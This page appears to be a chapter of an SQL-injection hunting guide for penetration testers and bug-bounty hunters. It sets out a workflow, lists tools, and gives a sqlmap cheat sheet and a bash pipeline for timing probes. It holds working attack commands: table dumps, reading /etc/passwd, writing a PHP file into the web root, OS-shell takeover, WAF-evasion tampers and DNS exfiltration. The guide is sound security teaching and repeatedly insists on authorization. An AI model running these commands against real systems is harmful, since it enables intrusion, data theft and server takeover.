# Methodology & Tooling

A repeatable end-to-end workflow for hunting SQLi at scale, plus the tools that make each
step fast. Works for a single app or a wide bug-bounty scope. Legend: `‹…›` placeholder ·
`⚑` gotcha · `★` high-signal.

---

## End-to-end workflow

### 1. Map the attack surface
- Proxy everything through **Burp** (or ZAP/Caido). Browse the app logged-in and -out so
  proxy history fills.
- **Crawl & collect params:** `katana`, `gau`, `waybackurls`, `hakrawler`, `paramspider`,
  Burp crawl; normalize with `uro`, extract with `unfurl`/`qsreplace`.
- **Enumerate every input** (`02`): query/path params, POST bodies (form/JSON/XML/
  multipart), headers (`User-Agent`, `Referer`, `X-Forwarded-*`, `Host`, custom), cookies,
  GraphQL/REST args, WebSocket frames. Discover hidden params with `arjun`/`x8`.
- Note which inputs look like they feed **sort/order/limit/column** (ORM-raw candidates,
  `08`) and which get **stored** (second-order candidates).

### 2. Detect (reflected, blind, stored)
- For each input send the fault/differential probes (`03` §A): `'`, `''`, numeric
  arithmetic, boolean pair, then **time** and **OOB** for the silent ones.
- For **stored/second-order**, plant quote markers then exercise every downstream view/
  export/admin/job (`08`).
- Automate the sweep: `gf sqli`, then feed candidate URLs to a scanner (below). ⚑ A scanner
  hit is a lead, not a finding — confirm manually.

### 3. Fingerprint context + DBMS
- Identify the clause (`02`) from the raw query behaviour (string vs numeric vs ORDER BY vs
  INSERT…).
- Fingerprint the DBMS (`04`): concat differential, version func, comment style, error
  signature — *before* firing complex payloads.

### 4. Confirm the channel + minimal breakout
- Pick the fastest paying channel (`01` selector): UNION → error → boolean → time → OOB.
- Prove it with the smallest payload; comment/balance the tail.
- If blocked, climb the WAF ladder (`05`) one dimension at a time.

### 5. Weaponize + escalate impact
- Enumerate schema → extract the minimum sensitive data that proves severity → push toward
  auth bypass / file read / file write / RCE / privesc where in scope (`07`).
- Automate the grind (sqlmap/ghauri) once the template is proven manually.

### 6. Document
- Minimal reproducible PoC, raw request/response (or timing/collaborator evidence), DBMS +
  context + channel, any bypass used, highest demonstrated impact, remediation (`07`
  checklist).

---

## Tools

### Proxies / manual
- **Burp Suite** — Repeater (iterate payloads), Intruder/**Turbo Intruder** (binary-search
  blind extraction, encoding fuzz), **Collaborator** (OOB/OAST), match/replace for
  header/cookie injection, the **SQLi scanner** in active scan.
- **Caido** — fast modern alternative, good automation/workflows.
- **ZAP** — free; active-scan SQLi rules + fuzzer.

### Automated SQLi tools
- **sqlmap** ★ — the standard. Detection + exploitation across all major DBMS, all five
  techniques (`BEUST`), WAF tampers, OOB (`--dns-domain`), file/OS takeover. Flags below.
- **ghauri** — lighter, newer; often confirms/extracts where sqlmap stalls, strong on blind
  boolean/time. Flags mirror sqlmap. Use as a second opinion
  ([repo](https://github.com/CybroZeus/Ghauri)). ⚑ Fewer tampers and no OS-takeover breadth
  — keep sqlmap for RCE/file work.
- **NoSQLMap / nosqli** — when the backend turns out non-relational (`08`).
- **nuclei** — templated checks for known reflected/error patterns and specific SQLi CVEs.
- **wafw00f** — identify the WAF to pick targeted evasions (`05`).

### Recon / param discovery
- `katana`, `hakrawler`, `gospider` (crawl); `gau`, `waybackurls` (historical URLs).
- `arjun`, `x8`, `paramspider` (parameter discovery); `gf sqli`, `qsreplace`, `uro`
  (pattern/dedupe).

### Manual confirmation helpers
- A tiny binary-search script (boolean/time) when you don't want to touch the live DB with
  a full sqlmap run.
- **Collaborator / interactsh / your own authoritative DNS** for OOB (`06`).

---

## sqlmap — useful flags & tampers

```bash
# feed a raw request (keeps headers, cookies, method, body) — the cleanest entry
sqlmap -r req.txt --batch

# scope & target
-p id                      # test only this parameter
--dbms=mysql               # skip DBMS detection once known
--technique=BEUST          # B=boolean E=error U=union S=stacked T=time (restrict to speed up)
--level=5 --risk=3         # deeper tests + riskier payloads (OR-based, time)

# enumeration → dump
--current-user --current-db --is-dba --banner
--dbs --tables --columns
-D ‹db› -T users --dump
--dump-all --exclude-sysdbs

# blind tuning
--time-sec=5               # per-request delay for time-based
--string='Welcome'         # pin the TRUE marker for boolean
--technique=T              # force time-only when everything is silent

# OOB
--dns-domain=‹ID›.oast.site    # DNS exfil (needs you to control the zone)

# WAF evasion
--tamper=between,randomcase,space2comment
--random-agent --chunked --delay=1 --safe-url=‹url› --safe-freq=5
--list-tampers                 # see all ~60+ tampers

# takeover (own/authorized systems only)
--file-read=/etc/passwd
--file-write=local.php --file-dest=/var/www/html/x.php
--os-shell   --os-cmd='id'     # MSSQL xp_cmdshell / PG COPY..PROGRAM / MySQL UDF
--sql-shell  --sql-query='SELECT @@version'
```

**High-value tampers** (chain 1–2 at a time, watch for broken payloads): `space2comment`,
`space2plus`, `space2hash`, `between`, `charencode`, `charunicodeencode`, `randomcase`,
`versionedkeywords`/`versionedmorekeywords`, `equaltolike`, `concat2concatws`,
`modsecurityversioned`, `apostrophemask`, `commalesslimit`, `commalessmid`, `0x2char`.
([StationX sqlmap cheat sheet](https://www.stationx.net/sqlmap-cheat-sheet/) ·
[HackTricks sqlmap](https://book.hacktricks.xyz/pentesting-web/sql-injection/sqlmap) ·
[sqlmap usage wiki](https://github.com/sqlmapproject/sqlmap/wiki/usage)).

⚑ **Scope hygiene with sqlmap:** `--batch` auto-answers prompts; add `--delay`/`--safe-freq`
to respect rate limits; prefer `--technique` subsets and a single `-p` to avoid hammering
the target; never run `--os-shell`/`--file-write`/`--dump-all` outside explicit
authorization.

---

## Scaling across a wide scope (bug bounty)

```
subdomains → live hosts → crawl + historical URLs → extract params
   → inject detection probes into all params (qsreplace)
   → bucket by response differential (error / boolean / timing)
   → sqlmap/ghauri the promising buckets (restrict --technique, --level per signal)
   → manual context + DBMS fingerprint on anything interesting
   → blind: plant time/OOB probes in headers/cookies/stored fields across the whole scope
```

Example glue (detection only, verify by hand):
```bash
gau ‹domain› | uro | grep '=' \
  | qsreplace "' AND SLEEP(0)-- -" \
  | while read u; do t=$(curl -s -o /dev/null -w '%{time_total}' "$u"); \
      echo "$t  $u"; done | sort -rn | head
# then re-test top candidates with SLEEP(5) vs SLEEP(0) to confirm a timing differential.
```

**Blind everywhere:** seed time/OOB probes into `User-Agent`, `Referer`,
`X-Forwarded-For`, cookies, and free-text/stored fields across the scope; let OOB marinate
and watch your collaborator.

> ⚑ Automated "vulnerable" ≠ exploitable. A scanner/timing hit still needs manual context
> classification and a clean confirmation before you report it. Keep all activity within
> the authorized scope, respect rate limits and out-of-scope lists, and never run
> destructive statements or mass-dump real user data to "prove" a finding.
